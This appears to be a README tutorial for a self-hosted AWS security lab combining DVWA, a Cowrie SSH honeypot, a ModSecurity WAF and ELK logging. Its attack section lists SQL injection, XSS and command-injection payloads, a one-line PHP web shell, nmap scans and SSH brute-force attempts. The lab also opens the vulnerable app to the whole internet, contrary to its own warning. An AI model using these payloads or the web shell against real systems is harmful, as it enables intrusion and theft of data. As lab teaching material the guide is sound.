# 🛡️ Cybersecurity Lab - AWS EC2 Security Testing Environment

A complete guide for building a professional cybersecurity testing lab on AWS EC2, featuring vulnerable web applications, honeypots, WAF protection, and centralized logging.

![License](https://img.shields.io/badge/license-MIT-blue.svg)
![AWS](https://img.shields.io/badge/AWS-EC2-orange.svg)
![Ubuntu](https://img.shields.io/badge/Ubuntu-22.04-E95420.svg)

## 📋 Table of Contents

- [Overview](#overview)
- [Architecture](#architecture)
- [Prerequisites](#prerequisites)
- [Section 1: DVWA Server Setup](#section-1-dvwa-server-setup)
- [Section 2: Install DVWA](#section-2-install-dvwa)
- [Section 3: Cowrie Honeypot](#section-3-cowrie-honeypot)
- [Section 4: Attack Simulations](#section-4-attack-simulations)
- [Section 5: ModSecurity WAF](#section-5-modsecurity-waf)
- [Section 6: ELK Stack Logging](#section-6-elk-stack-logging)
- [Quick Reference](#quick-reference)
- [Troubleshooting](#troubleshooting)
- [Security Warning](#security-warning)

---

## 🎯 Overview

This lab environment provides hands-on experience with:

- **DVWA (Damn Vulnerable Web Application)** - Intentionally vulnerable web app for testing
- **Cowrie Honeypot** - SSH honeypot to capture attack attempts
- **ModSecurity WAF** - Web Application Firewall for protection
- **ELK Stack** - Centralized logging and monitoring (Elasticsearch, Logstash, Kibana)
- **Attack Simulations** - Nmap, SQL injection, XSS, command injection, and more

---

## 🏗️ Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                     AWS VPC (10.0.0.0/16)                   │
│                                                              │
│  ┌────────────────────────────────────────────────────┐    │
│  │         Public Subnet (10.0.0.0/20)                │    │
│  │                                                      │    │
│  │  ┌──────────────────┐      ┌──────────────────┐   │    │
│  │  │  DVWA Server     │      │  ELK Stack       │   │    │
│  │  │  - Apache        │      │  - Elasticsearch │   │    │
│  │  │  - MySQL         │◄────►│  - Logstash      │   │    │
│  │  │  - DVWA          │      │  - Kibana        │   │    │
│  │  │  - Cowrie        │      │                  │   │    │
│  │  │  - ModSecurity   │      │                  │   │    │
│  │  │  - Filebeat      │      │                  │   │    │
│  │  └──────────────────┘      └──────────────────┘   │    │
│  │         ▲                          ▲               │    │
│  └─────────┼──────────────────────────┼───────────────┘    │
│            │                          │                     │
└────────────┼──────────────────────────┼─────────────────────┘
             │                          │
             │                          │
        ┌────▼────┐                ┌───▼────┐
        │ Attacker │                │ Admin  │
        │ (You)    │                │ (You)  │
        └──────────┘                └────────┘
```

---

## 📦 Prerequisites

- AWS account with EC2 access
- Basic knowledge of Linux command line
- Understanding of networking concepts
- Nmap installed on your local machine (for attack simulation)

---

## 🚀 Section 1: DVWA Server Setup

### Step 1: Terminate Current Instance (If Applicable)

1. Go to **EC2 Dashboard** → **Instances**
2. Select your old instance (if any)
3. **Instance State** → **Terminate instance**
4. Confirm termination

### Step 2: Launch New Instance in Public Subnet

1. Click **"Launch Instance"**
2. **Name:** `DVWA-Server`
3. **AMI:** Ubuntu Server 22.04 LTS
4. **Instance type:** `t2.micro` (or `t2.small` for better performance)
5. **Key pair:** Create new or select existing

### Step 3: Network Settings (CRITICAL)

| Setting | Value |
|---------|-------|
| **VPC** | Security-Lab-VPC |
| **Subnet** | PUBLIC subnet (Security-Lab-VPC-subnet-public1) <br> CIDR: 10.0.0.0/20 |
| **Auto-assign Public IP** | ✅ Enable |
| **Security Group** | Create new: `DVWA-SG` |

### Step 4: Configure Security Group Rules

Add these inbound rules to **DVWA-SG**:

| Type | Port | Source | Description |
|------|------|--------|-------------|
| SSH | 22 | My IP | SSH access from your computer |
| HTTP | 80 | 0.0.0.0/0 | DVWA web interface |
| HTTPS | 443 | 0.0.0.0/0 | Secure web access |
| All ICMP - IPv4 | - | 0.0.0.0/0 | Allow ping for testing |
| Custom TCP | 8080 | 0.0.0.0/0 | Alternative web port |
| Custom TCP | 2222 | 0.0.0.0/0 | Cowrie SSH Honeypot |

### Step 5: Storage and Launch

1. **Storage:** 8 GiB (or 16 GiB if installing additional tools)
2. Click **"Launch instance"**
3. Wait 2-3 minutes for instance to start

### Step 6: Connect to Instance

1. Once running, select the instance
2. Click **"Connect"**
3. Choose **"EC2 Instance Connect"**
4. Click **"Connect"** - browser terminal will open

---

## 🌐 Section 2: Install DVWA

### Installation Commands

#### 1. Update System
```bash
sudo apt update && sudo apt upgrade -y
```

#### 2. Install Required Packages
```bash
sudo apt install -y apache2 mysql-server php php-mysqli php-gd libapache2-mod-php git
```

#### 3. Start and Enable Services
```bash
sudo systemctl start apache2
sudo systemctl enable apache2
sudo systemctl start mysql
sudo systemctl enable mysql
```

#### 4. Download DVWA
```bash
cd /var/www/html
sudo git clone https://github.com/digininja/DVWA.git
```

#### 5. Set Permissions
```bash
sudo chown -R www-data:www-data /var/www/html/DVWA
sudo chmod -R 755 /var/www/html/DVWA
```

#### 6. Configure DVWA
```bash
cd /var/www/html/DVWA/config
sudo cp config.inc.php.dist config.inc.php
```

#### 7. Setup MySQL Database

**Enter MySQL as root:**
```bash
sudo mysql -u root
```

**Run these commands inside MySQL (one at a time):**
```sql
CREATE DATABASE dvwa;
CREATE USER 'dvwa'@'localhost' IDENTIFIED BY 'p@ssw0rd';
GRANT ALL PRIVILEGES ON dvwa.* TO 'dvwa'@'localhost';
FLUSH PRIVILEGES;
EXIT;
```

#### 8. Configure PHP Settings
```bash
sudo sed -i 's/allow_url_include = Off/allow_url_include = On/' /etc/php/*/apache2/php.ini
sudo systemctl restart apache2
```

#### 9. Create Apache Virtual Host
```bash
sudo bash -c 'cat > /etc/apache2/sites-available/dvwa.conf << EOF
<VirtualHost *:80>
    DocumentRoot /var/www/html/DVWA
    <Directory /var/www/html/DVWA>
        Options Indexes FollowSymLinks
        AllowOverride All
        Require all granted
    </Directory>
</VirtualHost>
EOF'

sudo a2ensite dvwa.conf
sudo systemctl reload apache2
```

### Access DVWA

1. Open your web browser
2. Go to: `http://YOUR_PUBLIC_IP/DVWA`
3. You should see the DVWA setup page
4. Click **"Create / Reset Database"** button at the bottom
5. **Login:**
   - Username: `admin`
   - Password: `password`

### Set Security Level

1. Once logged in, click **"DVWA Security"** in left menu
2. Select **"Low"** (for testing)
3. Click **"Submit"**

---

## 🍯 Section 3: Cowrie Honeypot

Cowrie is an SSH honeypot that logs all interaction attempts, allowing you to study attacker behavior.

### Installation Steps

#### 1. Install Dependencies
```bash
sudo apt install -y git python3-virtualenv libssl-dev libffi-dev build-essential libpython3-dev python3-minimal authbind virtualenv
```

#### 2. Create Cowrie User
```bash
sudo adduser --disabled-password --gecos "" cowrie
```

#### 3. Switch to Cowrie User and Install
```bash
sudo su - cowrie
git clone https://github.com/cowrie/cowrie.git
cd cowrie
python3 -m venv cowrie-env
source cowrie-env/bin/activate
pip install -r requirements.txt
pip install -e .
```

#### 4. Verify Installation
```bash
ls cowrie-env/bin | grep cowrie
```

#### 5. Start Cowrie
```bash
cowrie-env/bin/cowrie start
cowrie-env/bin/cowrie status
```

### Update Security Group for Honeypot

> **Note:** Port 2222 should already be in your DVWA-SG security group (from Section 1).

### Test the Honeypot

From your local computer:
```bash
ssh -p 2222 root@YOUR_PUBLIC_IP
```

Try fake credentials:
- Username: `root`, Password: `password`
- Username: `admin`, Password: `admin`

### View Honeypot Logs

On the server:
```bash
sudo su - cowrie
cd cowrie
tail -f var/log/cowrie/cowrie.log
```

---

## ⚔️ Section 4: Attack Simulations

> **Note:** Run these commands from your local machine (Command Prompt or PowerShell)

### Part 1: Nmap Reconnaissance & Scanning

#### Attack 1: Basic Port Scan
```bash
nmap YOUR_PUBLIC_IP
```
**Expected:** Port 22 (SSH), Port 80 (HTTP), Port 2222 (Cowrie)

#### Attack 2: Aggressive Scan (Service Detection)
```bash
nmap -A -T4 YOUR_PUBLIC_IP
```
**Flags:**
- `-A`: Aggressive mode (OS detection, version detection, script scanning)
- `-T4`: Faster timing template

#### Attack 3: Vulnerability Scan
```bash
nmap --script vuln YOUR_PUBLIC_IP
```

#### Attack 4: Full Port Scan
```bash
nmap -p- YOUR_PUBLIC_IP
```
*(Scans all 65,535 ports - takes longer)*

#### Attack 5: Stealth SYN Scan
```bash
nmap -sS YOUR_PUBLIC_IP
```
*May require admin privileges on Windows*

#### Attack 6: Service Version Detection
```bash
nmap -sV YOUR_PUBLIC_IP
```

#### Attack 7: OS Detection
```bash
nmap -O YOUR_PUBLIC_IP
```

### Part 2: Web Application Attacks (DVWA)

#### Attack 8: SQL Injection

1. Open browser: `http://YOUR_PUBLIC_IP/DVWA`
2. Login: `admin` / `password`
3. Go to **SQL Injection** module
4. Try these payloads in the **User ID** field:

**Basic SQL Injection:**
```sql
1' OR '1'='1
```

**Dump database names:**
```sql
1' UNION SELECT NULL, schema_name FROM information_schema.schemata#
```

**Dump table names:**
```sql
1' UNION SELECT NULL, table_name FROM information_schema.tables WHERE table_schema='dvwa'#
```

**Dump user data:**
```sql
1' UNION SELECT user, password FROM users#
```

#### Attack 9: XSS (Cross-Site Scripting)

Go to **XSS (Reflected)** module and try:
```html
<script>alert('XSS Attack!')</script>
```
```html
<img src=x onerror=alert('XSS')>
```

#### Attack 10: Command Injection

Go to **Command Injection** module and try:
```bash
127.0.0.1; whoami
```
```bash
127.0.0.1 && cat /etc/passwd
```
```bash
127.0.0.1 | ls -la
```

#### Attack 11: File Upload Vulnerability

1. Go to **File Upload** module
2. Create a simple PHP shell:
```php
<?php system($_GET['cmd']); ?>
```
3. Save as `shell.php` and upload
4. Execute it via the URL

### Part 3: Honeypot Attacks (Cowrie SSH)

#### Attack 12: SSH Brute Force

Try multiple SSH login attempts:
```bash
ssh -p 2222 root@YOUR_PUBLIC_IP
```

Try common passwords:
- `password`
- `123456`
- `admin`
- `root`

#### Attack 13: Check Honeypot Logs

On your DVWA server:
```bash
sudo su - cowrie
cd cowrie
cat var/log/cowrie/cowrie.json | grep -i "password"
```

### Monitoring Your Attacks

Open multiple terminal windows on the DVWA server:

**Terminal 1 - Apache Access Logs:**
```bash
sudo tail -f /var/log/apache2/access.log
```

**Terminal 2 - Apache Error Logs:**
```bash
sudo tail -f /var/log/apache2/error.log
```

**Terminal 3 - System Auth Logs:**
```bash
sudo tail -f /var/log/auth.log
```

**Terminal 4 - Cowrie Honeypot Logs:**
```bash
sudo su - cowrie
cd cowrie
tail -f var/log/cowrie/cowrie.log
```

---

## 🔥 Section 5: ModSecurity WAF

ModSecurity is an open-source Web Application Firewall (WAF) that protects against common web attacks.

### Part 1: Install ModSecurity

#### 1. Install ModSecurity
```bash
sudo apt update
sudo apt install -y libapache2-mod-security2
```

#### 2. Enable ModSecurity Module
```bash
sudo a2enmod security2
sudo systemctl restart apache2
```

#### 3. Verify Installation
```bash
apachectl -M | grep security
```
*You should see: `security2_module`*

### Part 2: Configure ModSecurity

#### 4. Copy Configuration File
```bash
sudo cp /etc/modsecurity/modsecurity.conf-recommended /etc/modsecurity/modsecurity.conf
```

#### 5. Enable ModSecurity

Edit the config file:
```bash
sudo nano /etc/modsecurity/modsecurity.conf
```

**Find this line (around line 7):**
```
SecRuleEngine DetectionOnly
```

**Change it to:**
```
SecRuleEngine On
```

**Important settings to verify:**
```conf
SecAuditEngine RelevantOnly
SecAuditLogRelevantStatus "^(?:5|4(?!04))"
SecAuditLogParts ABIJDEFHZ
SecAuditLog /var/log/apache2/modsec_audit.log
```

Save and exit: `Ctrl+X`, then `Y`, then `Enter`

### Part 3: Install OWASP Core Rule Set (CRS)

#### 6. Download OWASP CRS
```bash
cd /tmp
wget https://github.com/coreruleset/coreruleset/archive/refs/tags/v4.0.0.tar.gz
tar -xvzf v4.0.0.tar.gz
sudo mv coreruleset-4.0.0 /etc/modsecurity/crs
```

#### 7. Configure CRS
```bash
cd /etc/modsecurity/crs
sudo cp crs-setup.conf.example crs-setup.conf
```

#### 8. Enable CRS in Apache
```bash
sudo nano /etc/apache2/mods-enabled/security2.conf
```

Add these lines before the `</IfModule>` tag:
```apache
<IfModule security2_module>
    SecDataDir /var/cache/modsecurity
    IncludeOptional /etc/modsecurity/*.conf
    IncludeOptional /etc/modsecurity/crs/crs-setup.conf
    IncludeOptional /etc/modsecurity/crs/rules/*.conf
</IfModule>
```

#### 9. Create Required Directories
```bash
sudo mkdir -p /var/cache/modsecurity
sudo chown -R www-data:www-data /var/cache/modsecurity
sudo mkdir -p /var/log/apache2
sudo touch /var/log/apache2/modsec_audit.log
sudo chown www-data:www-data /var/log/apache2/modsec_audit.log
```

#### 10. Test and Restart
```bash
sudo apachectl -t
```
*Should show: `Syntax OK`*

```bash
sudo systemctl restart apache2
```

### Part 4: Test WAF Protection

**Test 1: SQL Injection (Should Be Blocked)**
```
http://YOUR_IP/DVWA/vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit
```
*Expected: 403 Forbidden error*

**Test 2: XSS Attack (Should Be Blocked)**
```
http://YOUR_IP/DVWA/vulnerabilities/xss_r/?name=<script>alert('XSS')</script>
```

### Part 5: Monitor WAF Logs

**View Blocked Attacks:**
```bash
sudo tail -f /var/log/apache2/modsec_audit.log
```

**Search for Specific Attacks:**
```bash
sudo grep "SQL Injection" /var/log/apache2/modsec_audit.log
sudo grep "XSS" /var/log/apache2/modsec_audit.log
sudo grep 'id "932' /var/log/apache2/modsec_audit.log
```

---

## 📊 Section 6: ELK Stack Logging

ELK Stack (Elasticsearch, Logstash, Kibana) provides centralized log collection, analysis, and visualization.

### Part 1: Launch ELK Stack Instance

#### Instance Configuration

| Setting | Value |
|---------|-------|
| **Name** | ELK-Stack-Server |
| **AMI** | Ubuntu Server 22.04 LTS |
| **Instance Type** | t2.medium (minimum) or t2.large |
| **VPC** | Security-Lab-VPC |
| **Subnet** | Public subnet (10.0.0.0/20) |
| **Auto-assign Public IP** | ✅ Enable |
| **Storage** | 20 GiB |

#### Security Group Rules for ELK-SG

| Type | Port | Source | Description |
|------|------|--------|-------------|
| SSH | 22 | My IP | SSH access |
| Custom TCP | 5601 | My IP | Kibana web interface |
| Custom TCP | 9200 | DVWA-SG | Elasticsearch API |
| Custom TCP | 5044 | DVWA-SG | Logstash Beats input |

### Part 2: Install ELK Stack

#### 1. Update System and Install Java
```bash
sudo apt update && sudo apt upgrade -y
sudo apt install -y openjdk-11-jdk
java -version
```

#### 2. Add Elastic Repository
```bash
wget -qO - https://artifacts.elastic.co/GPG-KEY-elasticsearch | sudo gpg --dearmor -o /usr/share/keyrings/elasticsearch-keyring.gpg

echo "deb [signed-by=/usr/share/keyrings/elasticsearch-keyring.gpg] https://artifacts.elastic.co/packages/8.x/apt stable main" | sudo tee /etc/apt/sources.list.d/elastic-8.x.list

sudo apt update
```

#### 3. Install Elasticsearch
```bash
sudo apt install -y elasticsearch
```

> **🔴 IMPORTANT:** Save the auto-generated password!

If you missed it, reset the password:
```bash
sudo /usr/share/elasticsearch/bin/elasticsearch-reset-password -u elastic
```

#### 4. Configure Elasticsearch
```bash
sudo nano /etc/elasticsearch/elasticsearch.yml
```

Find and modify these lines:
```yaml
network.host: 0.0.0.0
http.port: 9200
discovery.type: single-node
xpack.security.enabled: true
xpack.security.http.ssl.enabled: false
xpack.security.transport.ssl.enabled: false
```

#### 5. Start Elasticsearch
```bash
sudo systemctl daemon-reload
sudo systemctl enable elasticsearch
sudo systemctl start elasticsearch
sudo systemctl status elasticsearch
```

#### 6. Install and Configure Kibana
```bash
sudo apt install -y kibana
sudo nano /etc/kibana/kibana.yml
```

Modify:
```yaml
server.port: 5601
server.host: "0.0.0.0"
elasticsearch.hosts: ["http://localhost:9200"]
```

#### 7. Start Kibana
```bash
sudo systemctl enable kibana
sudo systemctl start kibana
```

#### 8. Access Kibana
```
http://YOUR_ELK_PUBLIC_IP:5601
```
**Login:**
- Username: `elastic`
- Password: (from step 3)

#### 9. Install Logstash
```bash
sudo apt install -y logstash
```

#### 10. Configure Logstash
```bash
sudo nano /etc/logstash/conf.d/beats-input.conf
```

Add this configuration (replace `YOUR_ELASTICSEARCH_PASSWORD_HERE`):
```conf
input {
  beats {
    port => 5044
  }
}

filter {
  # Parse ModSecurity logs
  if [fields][log_type] == "modsecurity" {
    grok {
      match => { "message" => "\[%{HTTPDATE:timestamp}\] %{DATA:unique_id} %{IP:client_ip} %{NUMBER:client_port} %{IP:server_ip} %{NUMBER:server_port}" }
    }
    mutate {
      add_field => { "log_source" => "modsecurity" }
    }
  }

  # Parse Apache access logs
  if [fields][log_type] == "apache_access" {
    grok {
      match => { "message" => '%{IPORHOST:client_ip} %{USER:ident} %{USER:auth} \[%{HTTPDATE:timestamp}\] "%{WORD:method} %{DATA:request} HTTP/%{NUMBER:http_version}" %{NUMBER:response_code} (?:%{NUMBER:bytes}|-)' }
    }
    mutate {
      add_field => { "log_source" => "apache_access" }
    }
  }

  # Parse Cowrie honeypot logs
  if [fields][log_type] == "cowrie" {
    json {
      source => "message"
    }
    mutate {
      add_field => { "log_source" => "cowrie_honeypot" }
    }
  }

  # Add geolocation
  geoip {
    source => "client_ip"
    target => "geoip"
  }
}

output {
  elasticsearch {
    hosts => ["localhost:9200"]
    user => "elastic"
    password => "YOUR_ELASTICSEARCH_PASSWORD_HERE"
    index => "security-logs-%{+YYYY.MM.dd}"
  }
  
  stdout {
    codec => rubydebug
  }
}
```

#### 11. Start Logstash
```bash
sudo systemctl enable logstash
sudo systemctl start logstash
sudo systemctl status logstash
```

### Part 3: Install Filebeat on DVWA Server

Connect to your **DVWA server** terminal.

#### 1. Install Filebeat
```bash
wget -qO - https://artifacts.elastic.co/GPG-KEY-elasticsearch | sudo gpg --dearmor -o /usr/share/keyrings/elasticsearch-keyring.gpg

echo "deb [signed-by=/usr/share/keyrings/elasticsearch-keyring.gpg] https://artifacts.elastic.co/packages/8.x/apt stable main" | sudo tee /etc/apt/sources.list.d/elastic-8.x.list

sudo apt update
sudo apt install -y filebeat
```

#### 2. Configure Filebeat
```bash
sudo nano /etc/filebeat/filebeat.yml
```

Replace the entire content with:
```yaml
filebeat.inputs:

# Apache Access Logs
- type: log
  enabled: true
  paths:
    - /var/log/apache2/access.log
  fields:
    log_type: apache_access

# Apache Error Logs
- type: log
  enabled: true
  paths:
    - /var/log/apache2/error.log
  fields:
    log_type: apache_error

# ModSecurity Audit Logs
- type: log
  enabled: true
  paths:
    - /var/log/apache2/modsec_audit.log
  fields:
    log_type: modsecurity

# Cowrie Honeypot Logs
- type: log
  enabled: true
  paths:
    - /home/cowrie/cowrie/var/log/cowrie/cowrie.json
  fields:
    log_type: cowrie
  json.keys_under_root: true
  json.add_error_key: true

# System Auth Logs (SSH attempts)
- type: log
  enabled: true
  paths:
    - /var/log/auth.log
  fields:
    log_type: auth

# Output to Logstash
output.logstash:
  hosts: ["YOUR_ELK_PRIVATE_IP:5044"]

# Elasticsearch connection (for setup only)
setup.kibana:
  host: "YOUR_ELK_PUBLIC_IP:5601"

# Logging
logging.level: info
logging.to_files: true
```

**Replace:**
- `YOUR_ELK_PRIVATE_IP` with the private IP of your ELK instance
- `YOUR_ELK_PUBLIC_IP` with the public IP of your ELK instance

#### 3. Set Permissions
```bash
sudo chmod 644 /var/log/apache2/access.log
sudo chmod 644 /var/log/apache2/error.log
sudo chmod 644 /var/log/apache2/modsec_audit.log
sudo usermod -a -G adm filebeat

# For Cowrie logs
sudo chmod 755 /home/cowrie/cowrie/var/log/cowrie/
sudo chmod 644 /home/cowrie/cowrie/var/log/cowrie/cowrie.json
```

#### 4. Start Filebeat
```bash
sudo systemctl enable filebeat
sudo systemctl start filebeat
sudo systemctl status filebeat
```

### Part 4: Create Kibana Dashboards

#### 1. Create Index Pattern

1. In Kibana, click **☰ menu** → **Management** → **Stack Management**
2. Click **Index Patterns**
3. Click **Create index pattern**
4. Index pattern name: `security-logs-*`
5. Time field: `@timestamp`
6. Click **Create**

#### 2. View Logs

Click **☰ menu** → **Discover** to view incoming logs

#### 3. Create Visualizations

**Recommended visualizations:**

1. **Attack Types Pie Chart** - Slice by `log_source.keyword`
2. **Attacks Over Time** - Line chart with `@timestamp`
3. **Top Attacking IPs** - Data table of `client_ip.keyword`
4. **Geographic Map** - Using `geoip.location`

#### 4. Create Dashboard

1. Click **☰ menu** → **Dashboard**
2. Click **Create dashboard**
3. Add your visualizations
4. Arrange and save as **"Security Monitoring Dashboard"**

---

## 📚 Quick Reference

### Access Points

| Service | URL / Command |
|---------|---------------|
| **DVWA** | `http://YOUR_DVWA_IP/DVWA` |
| **Kibana** | `http://YOUR_ELK_IP:5601` |
| **Cowrie Test** | `ssh -p 2222 root@YOUR_DVWA_IP` |

### Common Commands

| Task | Command |
|------|---------|
| **View Apache Access Logs** | `sudo tail -f /var/log/apache2/access.log` |
| **View Apache Error Logs** | `sudo tail -f /var/log/apache2/error.log` |
| **View WAF Logs** | `sudo tail -f /var/log/apache2/modsec_audit.log` |
| **View Cowrie Logs** | `tail -f /home/cowrie/cowrie/var/log/cowrie/cowrie.log` |
| **Restart Apache** | `sudo systemctl restart apache2` |
| **Start Cowrie** | `cowrie-env/bin/cowrie start` |
| **Check Elasticsearch** | `curl -X GET "localhost:9200"` |
| **Check Indices** | `curl -X GET "localhost:9200/_cat/indices?v"` |

### Default Credentials

| Service | Username | Password |
|---------|----------|----------|
| **DVWA** | `admin` | `password` |
| **Kibana/Elasticsearch** | `elastic` | *Auto-generated (save it!)* |
| **MySQL (DVWA)** | `dvwa` | `p@ssw0rd` |

---

## 🔧 Troubleshooting

### Services Won't Start
```bash
sudo systemctl status <service>
sudo journalctl -xe
```

### Filebeat Not Sending Logs
- Verify connectivity to ELK server
- Check Filebeat logs: `sudo journalctl -u filebeat -f`
- Ensure security groups allow port 5044

### Kibana Shows No Data
- Check index patterns and time range
- Verify Elasticsearch is running: `curl localhost:9200`
- Check Logstash logs: `sudo tail -f /var/log/logstash/logstash-plain.log`

### WAF Not Blocking
```bash
sudo apachectl -M | grep security
sudo tail -f /var/log/apache2/error.log
```

### Cowrie Won't Start
```bash
sudo su - cowrie
cd cowrie
cowrie-env/bin/cowrie status
tail -f var/log/cowrie/cowrie.log
```

---

## ⚠️ Security Warning

> **CRITICAL:** This environment is **intentionally vulnerable** for educational purposes.
> 
> - ❌ **NEVER** expose this lab to the public internet without proper safeguards
> - ✅ Always use AWS security groups to restrict access
> - ✅ Terminate instances when not in use to avoid charges
> - ✅ Keep all passwords secure, especially Elasticsearch password
> - ✅ This is for **AUTHORIZED TESTING ONLY** in your own controlled environment

---

## 📝 Important Notes

- **Costs:** Remember to stop/terminate EC2 instances when not in use
- **Passwords:** Save all passwords securely, especially Elasticsearch
- **Updates:** Keep all components updated for security and stability
- **Legal:** Only perform attacks on systems you own or have explicit permission to test

---

## 📄 License

This project is for educational purposes only.

---

## 🤝 Contributing

Feel free to submit issues, fork the repository, and create pull requests for any improvements.

---

## 📧 Contact

For questions or feedback, please open an issue in this repository.

---

**Happy Hacking! 🎩💻**

*Last Updated: February 2026*
